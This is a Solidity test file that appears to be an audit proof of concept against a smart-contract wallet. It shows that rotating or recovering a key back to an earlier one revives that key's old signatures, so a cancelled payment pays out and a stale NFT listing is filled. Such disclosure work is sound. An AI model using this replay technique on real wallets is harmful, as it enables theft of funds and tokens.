// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {IERC1271} from "@openzeppelin/contracts/interfaces/IERC1271.sol";
import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {QuantumBoys} from "../../src/QuantumBoys.sol";

/// Minimal ERC-1271 marketplace, shaped like Seaport's contract-offerer path: the seller's
/// signature over an order hash is checked with isValidSignature at fill time.
contract StaleMarket {
    QuantumBoys public immutable boys;

    constructor(QuantumBoys boys_) {
        boys = boys_;
    }

    function orderHash(address seller, uint256 id, uint256 price) public view returns (bytes32) {
        return keccak256(abi.encode(address(this), seller, id, price));
    }

    function fill(address seller, uint256 id, uint256 price, bytes calldata sig) external payable {
        require(msg.value == price, "price");
        require(
            IERC1271(seller).isValidSignature(orderHash(seller, id, price), sig) == IERC1271.isValidSignature.selector,
            "sig"
        );
        boys.transferFrom(seller, msg.sender, id);
        (bool ok,) = seller.call{value: price}("");
        require(ok, "pay");
    }
}

/// PoC: key-change-no-epoch-revives-old-signatures.
/// Seal signatures are bound to "whatever key is current", with no key epoch. If an old key
/// becomes current again, everything it ever signed (unsubmitted executes, ERC-1271 orders)
/// becomes valid again.
contract KeyChangeNoEpochRevivesOldSignaturesPoC is Base {
    Seal seal;
    bytes keyB = bytes("alice falcon key B");
    address payee = makeAddr("payee of a cancelled payment");

    function setUp() public override {
        super.setUp();
        seal = _aliceSeal();
        vm.deal(address(seal), 1 ether);
    }

    function _recoverTo(bytes memory newPk, bytes memory possession) internal {
        bytes32 h = keccak256(newPk);
        bytes memory bsig = slh.sign(aliceBackupPk, abi.encodePacked(seal.recoveryDigest(h, seal.recoveryNonce())));
        seal.startRecovery(h, aliceBackupPk, bsig);
        vm.warp(vm.getBlockTimestamp() + 7 days);
        seal.finishRecovery(newPk, possession);
    }

    /// Recovery A -> B -> A burns no nonce, so an execute that key A signed long ago for nonce 0
    /// (and that the owner considered dead once she moved to B) executes again.
    function test_recoveryRoundTrip_revivesUnsubmittedExecute() public {
        // 1) Alice (key A) signs "pay 0.5 ETH to payee", nonce 0, deadline +1 year. Never submitted.
        Seal.Call[] memory m = _call(payee, 0.5 ether, "");
        uint256 deadline = vm.getBlockTimestamp() + 365 days;
        bytes memory sigM = _signExec(seal, alicePk, m, deadline, 0);
        // The possession proof for key A on this Seal; it never changes (no epoch).
        bytes memory possessionA = _possession(seal, alicePk);

        // 2) She moves the Seal to key B via the backup key. M is dead while B is current.
        _recoverTo(keyB, _possession(seal, keyB));
        assertEq(seal.keyHash(), keccak256(keyB));
        vm.prank(relayer);
        vm.expectRevert(Seal.WrongKey.selector);
        seal.execute(m, deadline, 0, alicePk, sigM);

        // 3) Later the same key A is installed again by recovery (e.g. a wallet re-derives it from
        //    the old seed). The old possession proof for A is reused byte-for-byte.
        assertEq(_possession(seal, alicePk), possessionA, "possession proof has no epoch");
        _recoverTo(alicePk, possessionA);
        assertEq(seal.keyHash(), keccak256(alicePk));
        assertEq(seal.nonce(), 0, "two recoveries, nonce never moved");

        // 4) The relayer submits the long-dead message: it executes.
        uint256 before = payee.balance;
        vm.prank(relayer);
        seal.execute(m, deadline, 0, alicePk, sigM);
        assertEq(payee.balance - before, 0.5 ether, "cancelled payment revived and paid");
        assertEq(seal.nonce(), 1);
    }

    /// rotateKey A -> B -> A (each through execute): an ERC-1271 listing A signed, dead while B
    /// was current, becomes valid again and a buyer fills it at the stale price.
    function test_rotationRoundTrip_revivesStaleErc1271Listing() public {
        StaleMarket market = new StaleMarket(boys);
        _mint(address(seal), 1); // Boy #1, sealed
        uint256 id = 1;
        assertEq(boys.ownerOf(id), address(seal));
        assertTrue(boys.isSealed(id));

        // 1) Alice approves the market and lists Boy #1 at 0.001 ETH, signed with key A (ERC-1271).
        _exec(seal, alicePk, _call(address(boys), 0, abi.encodeCall(boys.setApprovalForAll, (address(market), true))), 0);
        uint256 stalePrice = 0.001 ether;
        bytes32 order = market.orderHash(address(seal), id, stalePrice);
        bytes memory listingSig =
            abi.encode(alicePk, falcon.sign(alicePk, abi.encodePacked(seal.erc1271Digest(order))));
        assertEq(seal.isValidSignature(order, listingSig), IERC1271.isValidSignature.selector);

        // 2) She "cancels" it by rotating to key B. The listing is dead.
        _exec(seal, alicePk, _call(address(seal), 0, abi.encodeCall(Seal.rotateKey, (keyB, _possession(seal, keyB)))), 0);
        assertEq(seal.isValidSignature(order, listingSig), bytes4(0xffffffff));
        address buyer = makeAddr("buyer");
        vm.deal(buyer, 1 ether);
        vm.prank(buyer);
        vm.expectRevert(bytes("sig"));
        market.fill{value: stalePrice}(address(seal), id, stalePrice, listingSig);

        // 3) Later key A is rotated back in (B signs it; A's possession proof is the same as ever).
        _exec(seal, keyB, _call(address(seal), 0, abi.encodeCall(Seal.rotateKey, (alicePk, _possession(seal, alicePk)))), 0);
        assertEq(seal.keyHash(), keccak256(alicePk));

        // 4) The old listing is valid again; the buyer takes the sealed Boy at the stale price.
        assertEq(seal.isValidSignature(order, listingSig), IERC1271.isValidSignature.selector);
        vm.prank(buyer);
        market.fill{value: stalePrice}(address(seal), id, stalePrice, listingSig);
        assertEq(boys.ownerOf(id), buyer, "stale listing filled after key came back");
    }
}
